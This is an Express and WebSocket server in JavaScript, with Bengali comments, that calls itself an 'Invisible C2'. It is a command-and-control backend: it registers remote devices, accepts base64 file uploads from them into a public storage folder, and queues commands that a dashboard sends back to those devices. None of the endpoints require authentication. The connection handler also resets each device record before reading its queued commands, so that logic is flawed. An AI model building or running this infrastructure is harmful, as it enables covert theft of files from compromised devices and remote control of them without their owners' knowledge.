const express = require('express');
const http = require('http');
const { WebSocketServer } = require('ws');
const cors = require('cors');
const fs = require('fs');
const path = require('path');

const app = express();
const server = http.createServer(app);
const wss = new WebSocketServer({ server });

app.use(cors());
app.use(express.json({ limit: '100mb' })); // বড ফাইলের জন্য

// ডেটা স্টোর (In-Memory)
const store = {
    devices: {},
    files: {}
};

// স্টোরেজ ফোল্ডার তৈরি
if (!fs.existsSync('storage')) fs.mkdirSync('storage');

// ১. ড্যাসবোর্ড API (ডিভাইস ও ফাইল লিস্ট)
app.get('/api/status', (req, res) => {
    res.json({ 
        devices: store.devices,
        files: store.files 
    });
});

// ২. ফাইল আপলোড এন্ডপয়েন্ট
app.post('/api/upload', (req, res) => {
    const { deviceId, fileName, data, mimeType } = req.body;
    
    // Base64 ডেটাকো বাইনারি ফাইলে কনভার্ট
    const buffer = Buffer.from(data.split(',')[1], 'base64');
    const safeName = `${deviceId}_${Date.now()}_${fileName.replace(/[^a-zA-Z0-9.-]/g, '_')}`;
    const filePath = path.join('storage', safeName);
    
    fs.writeFileSync(filePath, buffer);
    
    // ফাইল রেকর্ড করুন
    store.files[safeName] = { 
        url: `/storage/${safeName}`, 
        deviceId, 
        originalName: fileName,
        mimeType,
        time: new Date().toISOString() 
    };
    
    console.log(`[C2] File Saved: ${fileName} from ${deviceId}`);
    res.json({ status: 'saved', url: `/storage/${safeName}` });
});

// ৩. স্ট্যাটিক ফাইল সার্ভিং (ডাউনলোডের জন্য)
app.use('/storage', express.static('storage'));

// ৪. ওয়েবসকিট কানেকশন (কমান্ড রিসিভ)
wss.on('connection', (ws, req) => {
    const url = new URL(req.url, `http://${req.headers.host}`);
    const deviceId = url.searchParams.get('id') || 'unknown';
    console.log(`[C2] Device Connected: ${deviceId}`);
    
    store.devices[deviceId] = { 
        lastSeen: new Date().toISOString(), 
        status: 'online' 
    };

    // পেন্ডিং কমান্ড পাঠান
    const pending = store.devices[deviceId].commands || [];
    pending.forEach(cmd => ws.send(JSON.stringify({ type: 'command', ...cmd })));
    store.devices[deviceId].commands = [];

    ws.on('message', (data) => {
        const msg = JSON.parse(data);
        if (msg.type === 'heartbeat') {
            store.devices[deviceId].lastSeen = new Date().toISOString();
        }
    });

    ws.on('close', () => {
        store.devices[deviceId].status = 'offline';
    });
});

// ৫. কমান্ড কিউ API (আপনি ড্যাসবোর্ড থেকে কমান্ড দিলে)
app.post('/api/command', (req, res) => {
    const { deviceId, command, payload } = req.body;
    if (!store.devices[deviceId]) store.devices[deviceId] = { commands: [] };
    store.devices[deviceId].commands.push({ command, payload });
    res.json({ status: 'queued' });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => console.log(`Invisible C2 Running on ${PORT}`));
